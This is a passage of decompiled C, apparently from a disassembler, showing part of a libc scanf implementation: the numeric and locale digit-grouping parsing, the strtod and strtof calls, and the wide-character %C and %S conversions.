                  local_114 = pcVar28;
                  local_e8 = pcVar23;
                  local_b4 = 0;
                  local_ad = 'e';
                }
              }
              local_22c = local_218 >> 7 & 1;
              local_16c = local_168;
              local_110 = local_114;
              local_ec = local_e8;
              local_20b = '\0';
              do {
                pcVar28 = local_110;
                puVar16 = puVar6;
                if (9 < local_14c - 0x30) {
                  if (local_20b != '\0') {
                    if ((local_ad != (local_d8 + -1)[(int)local_110]) ||
                       ((local_14c != 0x2d && (local_14c != 0x2b)))) goto LAB_080d6794;
                    if (local_d8 == local_ec) {
                      local_ec = (char *)((int)local_d8 << 1);
                      if ((char *)((int)local_d8 << 1) < (char *)0x100) {
                        local_ec = (char *)0x100;
                      }
                      goto LAB_080d6d35;
                    }
                    goto LAB_080d6338;
                  }
                  if ((local_b4 != 0) &&
                     ((*(byte *)(local_214[0xd] + 1 + local_14c * 2) & 0x10) != 0)) {
                    if (local_d8 == local_ec) {
                      local_ec = (char *)((int)local_d8 << 1);
                      if ((char *)((int)local_d8 << 1) < (char *)0x100) {
                        local_ec = (char *)0x100;
                      }
                      iVar20 = -((int)local_ec * 4 + 0x10);
                      pcVar28 = (char *)((uint)(puVar6 + iVar20 + 0xf) & 0xfffffff0);
                      puVar16 = puVar6 + iVar20;
                      if (local_110 != (char *)0x0) {
                        *(char **)(puVar6 + iVar20 + -4) = local_d8;
                        *(char **)(puVar6 + iVar20 + -8) = local_110;
                        *(char **)(puVar6 + iVar20 + -0xc) = pcVar28;
                        *(undefined4 *)(puVar6 + iVar20 + -0x10) = 0x80d9634;
                        memcpy(*(void **)(puVar6 + iVar20 + -0xc),*(void **)(puVar6 + iVar20 + -8),
                               *(size_t *)(puVar6 + iVar20 + -4));
                        puVar16 = puVar6 + iVar20;
                      }
                    }
                    puVar6 = puVar16;
                    pcVar28[(int)local_d8] = (byte)local_14c;
                    local_d8 = local_d8 + 1;
                    local_110 = pcVar28;
                    local_20b = '\0';
                    goto LAB_080d62b4;
                  }
LAB_080d6794:
                  if (((local_d8 != (char *)0x0) && (local_20b == '\0')) &&
                     (local_ad == *(char *)(local_214[0xe] + (local_14c & 0xff) * 4))) {
                    if (local_d8 == local_ec) {
                      local_ec = (char *)((int)local_d8 << 1);
                      if ((char *)((int)local_d8 << 1) < (char *)0x100) {
                        local_ec = (char *)0x100;
                      }
                      iVar20 = -((int)local_ec * 4 + 0x10);
                      pcVar28 = (char *)((uint)(puVar6 + iVar20 + 0xf) & 0xfffffff0);
                      puVar16 = puVar6 + iVar20;
                      if (local_110 != (char *)0x0) {
                        *(char **)(puVar6 + iVar20 + -4) = local_d8;
                        *(char **)(puVar6 + iVar20 + -8) = local_110;
                        *(char **)(puVar6 + iVar20 + -0xc) = pcVar28;
                        *(undefined4 *)(puVar6 + iVar20 + -0x10) = 0x80d977a;
                        memcpy(*(void **)(puVar6 + iVar20 + -0xc),*(void **)(puVar6 + iVar20 + -8),
                               *(size_t *)(puVar6 + iVar20 + -4));
                        puVar16 = puVar6 + iVar20;
                      }
                    }
                    puVar6 = puVar16;
                    pcVar28[(int)local_d8] = local_ad;
                    local_d8 = local_d8 + 1;
                    local_110 = pcVar28;
                    local_20b = '\x01';
                    local_20c = '\x01';
                    goto LAB_080d62b4;
                  }
                  if ((int)local_21c < 1) {
                    local_19c = 0x7fffffff;
                  }
                  else {
                    local_19c = local_21c;
                  }
                  pbVar26 = local_200;
                  if (((local_20c == '\0') && (bVar21 = *local_200, local_14c == bVar21)) &&
                     (0 < (int)local_19c)) {
                    if (local_200[1] != 0) {
                      if (local_14c == 0xffffffff) {
                        *(undefined4 *)(in_GS_OFFSET + -0x18) = local_210;
                        pbVar26 = local_200 + 1;
                        goto LAB_080d6806;
                      }
                      local_18c = local_200 + 1;
                      local_124 = local_19c;
                      uVar25 = local_16c;
                      do {
                        pbVar26 = local_18c;
                        pbVar24 = (byte *)param_1->_IO_read_ptr;
                        if (pbVar24 < param_1->_IO_read_end) {
                          local_14c = (uint)*pbVar24;
                          param_1->_IO_read_ptr = (char *)(pbVar24 + 1);
                        }
                        else {
                          *(_IO_FILE **)(puVar6 + -4) = param_1;
                          *(undefined4 *)(puVar6 + -8) = 0x80daa02;
                          local_14c = __uflow(*(_IO_FILE **)(puVar6 + -4));
                        }
                        if (local_14c == 0xffffffff) {
                          local_210 = *(undefined4 *)(in_GS_OFFSET + -0x18);
                          local_16c = uVar25;
                          local_19c = local_124;
                          goto LAB_080d6806;
                        }
                        uVar25 = uVar25 + 1;
                        local_124 = local_124 - 1;
                        if (local_14c != *local_18c) {
                          local_16c = uVar25;
                          local_19c = local_124;
                          goto LAB_080d6806;
                        }
                        if (local_16c + local_19c == uVar25) {
                          local_16c = uVar25;
                          local_19c = local_124;
                          goto LAB_080d6806;
                        }
                        local_18c = local_18c + 1;
                      } while (pbVar26[1] != 0);
                      local_16c = uVar25;
                      local_19c = local_124;
                      bVar21 = *local_200;
                      pbVar26 = local_200;
                    }
joined_r0x080d6819:
                    while (bVar21 != 0) {
                      if (local_ec == local_d8) {
                        local_e4 = (char *)((int)local_d8 << 1);
                        if ((char *)((int)local_d8 << 1) < (char *)0x100) {
                          local_e4 = (char *)0x100;
                        }
                        iVar20 = -((int)local_e4 * 4 + 0x10);
                        pcVar28 = (char *)((uint)(puVar6 + iVar20 + 0xf) & 0xfffffff0);
                        if (local_110 == (char *)0x0) {
                          local_110 = pcVar28;
                          local_ec = local_e4;
                          puVar6 = puVar6 + iVar20;
                        }
                        else {
                          *(char **)(puVar6 + iVar20 + -4) = local_d8;
                          *(char **)(puVar6 + iVar20 + -8) = local_110;
                          *(char **)(puVar6 + iVar20 + -0xc) = pcVar28;
                          *(undefined4 *)(puVar6 + iVar20 + -0x10) = 0x80d68a8;
                          memcpy(*(void **)(puVar6 + iVar20 + -0xc),*(void **)(puVar6 + iVar20 + -8)
                                 ,*(size_t *)(puVar6 + iVar20 + -4));
                          local_110 = pcVar28;
                          local_ec = local_e4;
                          puVar6 = puVar6 + iVar20;
                        }
                      }
                      local_d8[(int)local_110] = *pbVar26;
                      local_d8 = local_d8 + 1;
                      bVar21 = pbVar26[1];
                      pbVar26 = pbVar26 + 1;
                    }
                    if (0 < (int)local_21c) {
                      local_21c = local_19c;
                      local_20c = '\x01';
                      goto LAB_080d62b4;
                    }
                    local_20c = '\x01';
                    goto LAB_080d62c4;
                  }
LAB_080d6806:
                  if (*pbVar26 == 0) {
                    bVar21 = *local_200;
                    pbVar26 = local_200;
                    goto joined_r0x080d6819;
                  }
                  pbVar24 = local_1fc;
                  if (local_22c != 0) {
                    if (local_1fc == (byte *)0x0) goto LAB_080d774d;
                    if (local_20c == '\0') {
                      iVar20 = (int)pbVar26 - (int)local_200;
                      if ((iVar20 < 1) || (*local_200 != *local_1fc)) {
                        local_228 = 0;
                      }
                      else {
                        iVar9 = 1;
                        pbVar26 = local_200;
                        do {
                          pbVar24 = pbVar24 + 1;
                          local_228 = iVar9;
                          if (iVar20 <= iVar9) break;
                          pbVar1 = pbVar26 + 1;
                          iVar9 = iVar9 + 1;
                          pbVar26 = pbVar26 + 1;
                        } while (*pbVar1 == *pbVar24);
                      }
                      if (local_228 != iVar20) goto LAB_080d7359;
                      bVar21 = *pbVar24;
                      if ((local_14c != bVar21) || ((int)local_19c < 1)) goto LAB_080d6dc4;
                      pbVar24 = pbVar24 + 1;
                      if (*pbVar24 != 0) {
                        if (local_14c == 0xffffffff) {
                          *(undefined4 *)(in_GS_OFFSET + -0x18) = local_210;
                          bVar21 = *pbVar24;
                          goto LAB_080d6dc4;
                        }
                        local_190 = pbVar24;
                        local_134[3] = local_19c;
                        uVar25 = local_16c;
                        do {
                          pbVar24 = local_190;
                          pbVar26 = (byte *)param_1->_IO_read_ptr;
                          if (pbVar26 < param_1->_IO_read_end) {
                            local_14c = (uint)*pbVar26;
                            param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
                          }
                          else {
                            *(_IO_FILE **)(puVar6 + -4) = param_1;
                            *(undefined4 *)(puVar6 + -8) = 0x80d9c0c;
                            local_14c = __uflow(*(_IO_FILE **)(puVar6 + -4));
                          }
                          if (local_14c == 0xffffffff) {
                            local_210 = *(undefined4 *)(in_GS_OFFSET + -0x18);
                            local_16c = uVar25;
                            local_19c = local_134[3];
                            bVar21 = *local_190;
                            goto LAB_080d6dc4;
                          }
                          uVar25 = uVar25 + 1;
                          local_134[3] = local_134[3] - 1;
                          bVar21 = *local_190;
                          if (local_14c != bVar21) {
                            local_16c = uVar25;
                            local_19c = local_134[3];
                            goto LAB_080d6dc4;
                          }
                          if (local_19c + local_16c == uVar25) {
                            local_16c = uVar25;
                            local_19c = local_134[3];
                            goto LAB_080d6dc4;
                          }
                          local_190 = local_190 + 1;
                        } while (pbVar24[1] != 0);
                        local_16c = uVar25;
                        local_19c = local_134[3];
                      }
                    }
                    else {
                      bVar21 = *local_1fc;
LAB_080d6dc4:
                      if (bVar21 != 0) goto LAB_080d774d;
                    }
                    if (*local_1fc != 0) {
                      pcVar28 = (char *)((int)local_d8 << 1);
                      pbVar26 = local_1fc;
                      do {
                        if (local_d8 == local_ec) {
                          local_ec = pcVar28;
                          if (pcVar28 < (char *)0x100) {
                            local_ec = (char *)0x100;
                          }
                          iVar20 = -((int)local_ec * 4 + 0x10);
                          local_23c = (char *)((uint)(puVar6 + iVar20 + 0xf) & 0xfffffff0);
                          if (local_110 == (char *)0x0) {
                            local_110 = (char *)((uint)(puVar6 + iVar20 + 0xf) & 0xfffffff0);
                            puVar6 = puVar6 + iVar20;
                          }
                          else {
                            *(char **)(puVar6 + iVar20 + -4) = local_d8;
                            *(char **)(puVar6 + iVar20 + -8) = local_110;
                            *(char **)(puVar6 + iVar20 + -0xc) = local_23c;
                            *(undefined4 *)(puVar6 + iVar20 + -0x10) = 0x80d6e77;
                            memcpy(*(void **)(puVar6 + iVar20 + -0xc),
                                   *(void **)(puVar6 + iVar20 + -8),
                                   *(size_t *)(puVar6 + iVar20 + -4));
                            local_110 = local_23c;
                            puVar6 = puVar6 + iVar20;
                          }
                        }
                        local_d8[(int)local_110] = *pbVar26;
                        local_d8 = local_d8 + 1;
                        pbVar26 = pbVar26 + 1;
                        pcVar28 = pcVar28 + 2;
                      } while (*pbVar26 != 0);
                    }
                    if (0 < (int)local_21c) {
                      local_21c = local_19c;
                      goto LAB_080d62b4;
                    }
                    goto LAB_080d62c4;
                  }
LAB_080d7359:
                  if (pbVar24 != (byte *)0x0) {
                    bVar21 = *pbVar24;
                    goto LAB_080d6dc4;
                  }
LAB_080d774d:
                  if (local_14c != 0xffffffff) {
                    local_16c = local_16c - 1;
                    *(uint *)(puVar6 + -4) = local_14c & 0xff;
                    *(_IO_FILE **)(puVar6 + -8) = param_1;
                    *(undefined4 *)(puVar6 + -0xc) = 0x80d776c;
                    _IO_sputbackc();
                  }
                  goto LAB_080d776e;
                }
                if (local_d8 == local_ec) {
                  local_ec = (char *)((int)local_d8 << 1);
                  if ((char *)((int)local_d8 << 1) < (char *)0x100) {
                    local_ec = (char *)0x100;
                  }
LAB_080d6d35:
                  iVar20 = -((int)local_ec * 4 + 0x10);
                  pcVar28 = (char *)((uint)(puVar6 + iVar20 + 0xf) & 0xfffffff0);
                  puVar16 = puVar6 + iVar20;
                  if (local_110 != (char *)0x0) {
                    *(char **)(puVar6 + iVar20 + -4) = local_d8;
                    *(char **)(puVar6 + iVar20 + -8) = local_110;
                    *(char **)(puVar6 + iVar20 + -0xc) = pcVar28;
                    *(undefined4 *)(puVar6 + iVar20 + -0x10) = 0x80d6d65;
                    memcpy(*(void **)(puVar6 + iVar20 + -0xc),*(void **)(puVar6 + iVar20 + -8),
                           *(size_t *)(puVar6 + iVar20 + -4));
                    puVar16 = puVar6 + iVar20;
                  }
                }
LAB_080d6338:
                puVar6 = puVar16;
                pcVar28[(int)local_d8] = (byte)local_14c;
                local_d8 = local_d8 + 1;
                local_110 = pcVar28;
LAB_080d62b4:
                if (0 < (int)local_21c) {
                  local_21c = local_21c - 1;
                }
LAB_080d62c4:
                if (local_21c == 0) goto LAB_080d776e;
                if (local_14c == 0xffffffff) {
                  *(undefined4 *)(in_GS_OFFSET + -0x18) = local_210;
                  goto LAB_080d776e;
                }
                pbVar26 = (byte *)param_1->_IO_read_ptr;
                if (pbVar26 < param_1->_IO_read_end) {
                  local_14c = (uint)*pbVar26;
                  param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
                }
                else {
                  *(_IO_FILE **)(puVar6 + -4) = param_1;
                  *(undefined4 *)(puVar6 + -8) = 0x80d92de;
                  local_14c = __uflow(*(_IO_FILE **)(puVar6 + -4));
                }
                if (local_14c == 0xffffffff) {
                  local_210 = *(undefined4 *)(in_GS_OFFSET + -0x18);
LAB_080d776e:
                  ppuVar27 = (undefined1 **)puVar6;
                  uVar31 = local_234;
                  if ((local_d8 == (char *)0x0) ||
                     ((local_b4 != 0 && ((local_d8 == (char *)0x2 || (local_20b == '\0'))))))
                  goto switchD_080d5718_caseD_26;
LAB_080d77a6:
                  if (local_ec == local_d8) {
                    local_e8 = (char *)((int)local_d8 << 1);
                    if ((char *)((int)local_d8 << 1) < (char *)0x100) {
                      local_e8 = (char *)0x100;
                    }
                    iVar20 = -((int)local_e8 * 4 + 0x10);
                    ppuVar27 = (undefined1 **)(puVar6 + iVar20);
                    local_114 = (char *)((uint)(puVar6 + iVar20 + 0xf) & 0xfffffff0);
                    if (local_110 != (char *)0x0) {
                      *(char **)(puVar6 + iVar20 + -4) = local_d8;
                      *(char **)(puVar6 + iVar20 + -8) = local_110;
                      *(char **)(puVar6 + iVar20 + -0xc) =
                           (char *)((uint)(puVar6 + iVar20 + 0xf) & 0xfffffff0);
                      *(undefined4 *)(puVar6 + iVar20 + -0x10) = 0x80d8d6b;
                      memcpy(*(void **)(puVar6 + iVar20 + -0xc),*(void **)(puVar6 + iVar20 + -8),
                             *(size_t *)(puVar6 + iVar20 + -4));
                      ppuVar27 = (undefined1 **)(puVar6 + iVar20);
                    }
                  }
                  else {
                    local_114 = local_110;
                    local_e8 = local_ec;
                    ppuVar27 = (undefined1 **)puVar6;
                  }
                  local_114[(int)local_d8] = '\0';
                  if ((local_218 & 2) == 0) {
                    if ((local_218 & 1) == 0) {
                      *(uint *)((int)ppuVar27 + -4) = local_218 & 0x80;
                      *(char ***)((int)ppuVar27 + -8) = &local_18;
                      *(char **)((int)ppuVar27 + -0xc) = local_114;
                      *(undefined4 *)((int)ppuVar27 + -0x10) = 0x80d7a2c;
                      lVar30 = (longdouble)__strtof_internal();
                      puVar12 = local_14;
                      if ((local_218 & 8) == 0) {
                        if (local_114 == local_18) goto LAB_080da58c;
                        if (local_1d4 == 0) {
                          local_14 = local_14 + 1;
                          pfVar13 = (float *)*puVar12;
                        }
                        else {
                          local_1c = (undefined4 *)param_3;
                          if (local_1d4 != 1) {
                            iVar20 = 0;
                            do {
                              local_1c = local_1c + 1;
                              iVar20 = iVar20 + 1;
                            } while (iVar20 != local_1d4 - 1);
                          }
                          puVar12 = local_1c;
                          local_1c = local_1c + 1;
                          pfVar13 = (float *)*puVar12;
                        }
                        if (local_20a != false) {
                          lVar30 = -lVar30;
                        }
                        *pfVar13 = (float)lVar30;
                      }
                    }
                    else {
                      *(uint *)((int)ppuVar27 + -4) = local_218 & 0x80;
                      *(char ***)((int)ppuVar27 + -8) = &local_18;
                      *(char **)((int)ppuVar27 + -0xc) = local_114;
                      *(undefined4 *)((int)ppuVar27 + -0x10) = 0x80d7809;
                      lVar30 = (longdouble)__strtod_internal();
                      puVar12 = local_14;
                      if ((local_218 & 8) == 0) {
                        if (local_114 == local_18) {
LAB_080da58c:
                          uVar25 = 2;
                          goto LAB_080d5401;
                        }
                        if (local_1d4 == 0) {
                          local_14 = local_14 + 1;
                          pdVar11 = (double *)*puVar12;
                        }
                        else {
                          local_1c = (undefined4 *)param_3;
                          if (local_1d4 != 1) {
                            iVar20 = 0;
                            do {
                              local_1c = local_1c + 1;
                              iVar20 = iVar20 + 1;
                            } while (iVar20 != local_1d4 - 1);
                          }
                          puVar12 = local_1c;
                          local_1c = local_1c + 1;
                          pdVar11 = (double *)*puVar12;
                        }
                        if (local_20a != false) {
                          lVar30 = -lVar30;
                        }
                        *pdVar11 = (double)lVar30;
                      }
                    }
                  }
                  else {
                    *(uint *)((int)ppuVar27 + -4) = local_218 & 0x80;
                    *(char ***)((int)ppuVar27 + -8) = &local_18;
                    *(char **)((int)ppuVar27 + -0xc) = local_114;
                    *(undefined4 *)((int)ppuVar27 + -0x10) = 0x80d80fd;
                    lVar30 = (longdouble)__strtold_internal();
                    puVar12 = local_14;
                    if ((local_218 & 8) == 0) {
                      if (local_114 == local_18) goto LAB_080da58c;
                      if (local_1d4 == 0) {
                        local_14 = local_14 + 1;
                        plVar14 = (longdouble *)*puVar12;
                      }
                      else {
                        local_1c = (undefined4 *)param_3;
                        if (local_1d4 != 1) {
                          iVar20 = 0;
                          do {
                            local_1c = local_1c + 1;
                            iVar20 = iVar20 + 1;
                          } while (iVar20 != local_1d4 - 1);
                        }
                        puVar12 = local_1c;
                        local_1c = local_1c + 1;
                        plVar14 = (longdouble *)*puVar12;
                      }
                      if (local_20a != false) {
                        lVar30 = -lVar30;
                      }
                      *plVar14 = lVar30;
                    }
                  }
                  uVar31 = local_234;
                  if (local_114 == local_18) goto switchD_080d5718_caseD_26;
                  uVar25 = local_218 & 8;
                  goto joined_r0x080d9d65;
                }
                local_16c = local_16c + 1;
              } while( true );
            }
            local_20a = local_14c == 0x2d;
            uVar31 = local_234;
            if (local_21c == 0) goto switchD_080d5718_caseD_26;
            pbVar26 = (byte *)param_1->_IO_read_ptr;
            if (pbVar26 < param_1->_IO_read_end) {
              local_14c = (uint)*pbVar26;
              param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
            }
            else {
              *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
              *(undefined4 *)((int)ppuVar27 + -8) = 0x80da89e;
              local_14c = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
            }
            uVar31 = local_234;
            if (local_14c != 0xffffffff) {
              local_168 = local_16c + 2;
              if (local_14c - 0x30 < 10) {
                iVar20 = (local_14c & 0xff) * 4;
                local_c0 = (char *)0x0;
                local_20c = '\0';
                iVar9 = local_214[0xe];
              }
              else {
                iVar20 = (local_14c & 0xff) * 4;
                iVar9 = local_214[0xe];
                if ((*(int *)(iVar9 + iVar20) == 0x69) || (*(int *)(iVar9 + iVar20) == 0x6e)) {
                  local_c0 = (char *)0x0;
                  local_20c = '\0';
                }
                else {
                  pbVar26 = local_200;
                  uVar25 = local_21c;
                  if ((int)local_21c < 1) {
                    uVar25 = 0x7fffffff;
                  }
                  while( true ) {
                    bVar21 = *pbVar26;
                    uVar22 = uVar25;
                    if ((local_14c != bVar21) || (uVar22 = uVar25 - 1, (int)uVar25 < 1))
                    goto LAB_080d8c14;
                    pbVar26 = pbVar26 + 1;
                    if (*pbVar26 == 0) goto LAB_080d8c1c;
                    if (local_14c == 0xffffffff) break;
                    pbVar24 = (byte *)param_1->_IO_read_ptr;
                    if (pbVar24 < param_1->_IO_read_end) {
                      local_14c = (uint)*pbVar24;
                      param_1->_IO_read_ptr = (char *)(pbVar24 + 1);
                    }
                    else {
                      *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
                      *(undefined4 *)((int)ppuVar27 + -8) = 0x80da5e4;
                      local_14c = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
                    }
                    if (local_14c == 0xffffffff) {
                      local_210 = *(undefined4 *)(in_GS_OFFSET + -0x18);
                      bVar21 = *pbVar26;
                      goto LAB_080d8c14;
                    }
                    local_168 = local_168 + 1;
                    uVar25 = uVar22;
                  }
                  *(undefined4 *)(in_GS_OFFSET + -0x18) = local_210;
                  bVar21 = *pbVar26;
LAB_080d8c14:
                  if (bVar21 != 0) {
                    iVar20 = 0;
                    iVar9 = (int)local_200 - (int)pbVar26;
                    while( true ) {
                      if (local_14c != 0xffffffff) {
                        *(uint *)((int)ppuVar27 + -4) = local_14c & 0xff;
                        *(_IO_FILE **)((int)ppuVar27 + -8) = param_1;
                        *(undefined4 *)((int)ppuVar27 + -0xc) = 0x80da951;
                        _IO_sputbackc();
                      }
                      uVar31 = local_234;
                      if (iVar9 == iVar20) break;
                      local_14c = (uint)pbVar26[iVar20 + -1];
                      iVar20 = iVar20 + -1;
                    }
                    goto switchD_080d5718_caseD_26;
                  }
LAB_080d8c1c:
                  if (*local_200 == 0) {
                    local_c0 = (char *)0x0;
                  }
                  else {
                    local_c0 = (char *)0x0;
                    puVar6 = (undefined1 *)ppuVar27;
                    do {
                      ppuVar27 = (undefined1 **)puVar6;
                      if (local_c0 == local_e8) {
                        local_e8 = (char *)((int)local_e8 << 1);
                        if (local_e8 < (char *)0x100) {
                          local_e8 = (char *)0x100;
                        }
                        iVar20 = -((int)local_e8 * 4 + 0x10);
                        ppuVar27 = (undefined1 **)(puVar6 + iVar20);
                        pcVar28 = (char *)((uint)(puVar6 + iVar20 + 0xf) & 0xfffffff0);
                        if (local_114 == (char *)0x0) {
                          local_114 = pcVar28;
                        }
                        else {
                          *(char **)(puVar6 + iVar20 + -4) = local_c0;
                          *(char **)(puVar6 + iVar20 + -8) = local_114;
                          *(char **)(puVar6 + iVar20 + -0xc) = pcVar28;
                          *(undefined4 *)(puVar6 + iVar20 + -0x10) = 0x80d9521;
                          memcpy(*(void **)(puVar6 + iVar20 + -0xc),*(void **)(puVar6 + iVar20 + -8)
                                 ,*(size_t *)(puVar6 + iVar20 + -4));
                          local_114 = pcVar28;
                          ppuVar27 = (undefined1 **)(puVar6 + iVar20);
                        }
                      }
                      local_c0[(int)local_114] = local_c0[(int)local_200];
                      local_c0 = local_c0 + 1;
                      puVar6 = (undefined1 *)ppuVar27;
                    } while (local_c0[(int)local_200] != '\0');
                  }
                  if (0 < (int)local_21c) {
                    local_21c = uVar22;
                  }
                  if (local_14c == 0xffffffff) {
                    *(undefined4 *)(in_GS_OFFSET + -0x18) = local_210;
                    bVar21 = 0xff;
                  }
                  else {
                    pbVar26 = (byte *)param_1->_IO_read_ptr;
                    if (pbVar26 < param_1->_IO_read_end) {
                      local_14c = (uint)*pbVar26;
                      param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
                    }
                    else {
                      *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
                      *(undefined4 *)((int)ppuVar27 + -8) = 0x80da822;
                      local_14c = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
                    }
                    if (local_14c == 0xffffffff) {
                      local_210 = *(undefined4 *)(in_GS_OFFSET + -0x18);
                      bVar21 = 0xff;
                    }
                    else {
                      local_168 = local_168 + 1;
                      bVar21 = (byte)local_14c;
                    }
                  }
                  if ((int)local_21c < 1) {
                    iVar20 = (uint)bVar21 * 4;
                    local_20c = '\x01';
                    iVar9 = local_214[0xe];
                    goto LAB_080d61b9;
                  }
                  iVar20 = (local_14c & 0xff) * 4;
                  local_21c = uVar22;
                  local_20c = '\x01';
                  iVar9 = local_214[0xe];
                }
              }
              if (0 < (int)local_21c) {
                local_21c = local_21c - 1;
              }
              goto LAB_080d61b9;
            }
            goto switchD_080d5718_caseD_26;
          case 0x43:
switchD_080d5718_caseD_43:
            local_218 = local_218 >> 3;
            uVar25 = local_218 & 1;
            if (uVar25 == 0) {
              if (local_1d4 == 0) {
                local_14 = local_14 + 1;
                local_150 = (undefined4 *)*puVar12;
              }
              else {
                local_1c = (undefined4 *)param_3;
                if (local_1d4 != 1) {
                  iVar20 = 0;
                  do {
                    local_1c = local_1c + 1;
                    iVar20 = iVar20 + 1;
                  } while (iVar20 != local_1d4 - 1);
                }
                puVar12 = local_1c;
                local_1c = local_1c + 1;
                local_150 = (undefined4 *)*puVar12;
              }
              if (local_150 == (undefined4 *)0x0) goto switchD_080d5718_caseD_26;
            }
            if (local_14c == 0xffffffff) goto LAB_080d53d7;
            pbVar26 = (byte *)param_1->_IO_read_ptr;
            if (pbVar26 < param_1->_IO_read_end) {
              local_14c = (uint)*pbVar26;
              param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
            }
            else {
              *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
              *(undefined4 *)((int)ppuVar27 + -8) = 0x80dab4f;
              local_14c = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
            }
            if (local_14c == 0xffffffff) goto LAB_080d53e8;
            local_16c = local_16c + 1;
            local_2c = 0;
            local_28 = 0;
            while( true ) {
              local_4c[0] = (byte)local_14c;
              if (uVar25 == 0) {
                while( true ) {
                  *(undefined4 **)((int)ppuVar27 + -4) = &local_2c;
                  *(undefined4 *)((int)ppuVar27 + -8) = 1;
                  *(undefined1 **)((int)ppuVar27 + -0xc) = local_4c;
                  *(undefined4 **)((int)ppuVar27 + -0x10) = local_150;
                  *(undefined4 *)((int)ppuVar27 + -0x14) = 0x80daaf7;
                  sVar4 = mbrtowc(*(wchar_t **)((int)ppuVar27 + -0x10),
                                  *(char **)((int)ppuVar27 + -0xc),*(size_t *)((int)ppuVar27 + -8),
                                  *(mbstate_t **)((int)ppuVar27 + -4));
                  if (sVar4 != 0xfffffffe) break;
                  if (local_14c == 0xffffffff) goto LAB_080d6cb6;
                  pbVar26 = (byte *)param_1->_IO_read_ptr;
                  if (pbVar26 < param_1->_IO_read_end) {
                    local_14c = (uint)*pbVar26;
                    param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
                  }
                  else {
                    *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
                    *(undefined4 *)((int)ppuVar27 + -8) = 0x80dab61;
                    local_14c = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
                  }
                  if (local_14c == 0xffffffff) goto LAB_080d6cb6;
                  local_16c = local_16c + 1;
                  local_4c[0] = (byte)local_14c;
                }
              }
              else {
                *(undefined4 **)((int)ppuVar27 + -4) = &local_2c;
                *(undefined4 *)((int)ppuVar27 + -8) = 1;
                *(undefined1 **)((int)ppuVar27 + -0xc) = local_4c;
                *(undefined4 *)((int)ppuVar27 + -0x10) = 0;
                *(undefined4 *)((int)ppuVar27 + -0x14) = 0x80d5917;
                sVar4 = mbrtowc(*(wchar_t **)((int)ppuVar27 + -0x10),
                                *(char **)((int)ppuVar27 + -0xc),*(size_t *)((int)ppuVar27 + -8),
                                *(mbstate_t **)((int)ppuVar27 + -4));
                while (sVar4 == 0xfffffffe) {
                  if (local_14c == 0xffffffff) goto LAB_080d6cb6;
                  pbVar26 = (byte *)param_1->_IO_read_ptr;
                  if (pbVar26 < param_1->_IO_read_end) {
                    local_14c = (uint)*pbVar26;
                    param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
                  }
                  else {
                    *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
                    *(undefined4 *)((int)ppuVar27 + -8) = 0x80d9230;
                    local_14c = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
                  }
                  if (local_14c == 0xffffffff) goto LAB_080d6cb6;
                  local_16c = local_16c + 1;
                  local_4c[0] = (byte)local_14c;
                  *(undefined4 **)((int)ppuVar27 + -4) = &local_2c;
                  *(undefined4 *)((int)ppuVar27 + -8) = 1;
                  *(undefined1 **)((int)ppuVar27 + -0xc) = local_4c;
                  *(undefined4 *)((int)ppuVar27 + -0x10) = 0;
                  *(undefined4 *)((int)ppuVar27 + -0x14) = 0x80d5977;
                  sVar4 = mbrtowc(*(wchar_t **)((int)ppuVar27 + -0x10),
                                  *(char **)((int)ppuVar27 + -0xc),*(size_t *)((int)ppuVar27 + -8),
                                  *(mbstate_t **)((int)ppuVar27 + -4));
                }
              }
              if (sVar4 != 1) goto LAB_080d6cb6;
              local_150 = local_150 + 1;
              local_21c = local_21c - 1;
              uVar31 = local_234;
              if ((int)local_21c < 1) goto joined_r0x080d9d65;
              if (local_14c == 0xffffffff) break;
              pbVar26 = (byte *)param_1->_IO_read_ptr;
              if (pbVar26 < param_1->_IO_read_end) {
                local_14c = (uint)*pbVar26;
                param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
              }
              else {
                *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
                *(undefined4 *)((int)ppuVar27 + -8) = 0x80d9d86;
                local_14c = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
              }
              if (local_14c == 0xffffffff) {
                local_210 = *(undefined4 *)(in_GS_OFFSET + -0x18);
                uVar31 = local_234;
joined_r0x080d9d65:
                if (uVar25 == 0) goto LAB_080d60a0;
                goto LAB_080d5dfa;
              }
              local_16c = local_16c + 1;
            }
            *(undefined4 *)(in_GS_OFFSET + -0x18) = local_210;
            goto joined_r0x080d9d65;
          case 0x53:
switchD_080d5718_caseD_53:
            local_134[1] = local_218 >> 3 & 1;
            if (local_134[1] == 0) {
              if ((local_218 & 0x100) == 0) {
                if (local_1d4 == 0) {
                  local_14 = local_14 + 1;
                  local_150 = (undefined4 *)*puVar12;
                }
                else {
                  local_1c = (undefined4 *)param_3;
                  if (local_1d4 != 1) {
                    iVar20 = 0;
                    do {
                      local_1c = local_1c + 1;
                      iVar20 = iVar20 + 1;
                    } while (iVar20 != local_1d4 - 1);
                  }
                  puVar12 = local_1c;
                  local_1c = local_1c + 1;
                  local_150 = (undefined4 *)*puVar12;
                }
              }
              else {
                if (local_1d4 == 0) {
                  local_14 = local_14 + 1;
                  local_1f4 = (int *)*puVar12;
                }
                else {
                  local_1c = (undefined4 *)param_3;
                  if (local_1d4 != 1) {
                    iVar20 = 0;
                    do {
                      local_1c = local_1c + 1;
                      iVar20 = iVar20 + 1;
                    } while (iVar20 != local_1d4 - 1);
                  }
                  puVar12 = local_1c;
                  local_1c = local_1c + 1;
                  local_1f4 = (int *)*puVar12;
                }
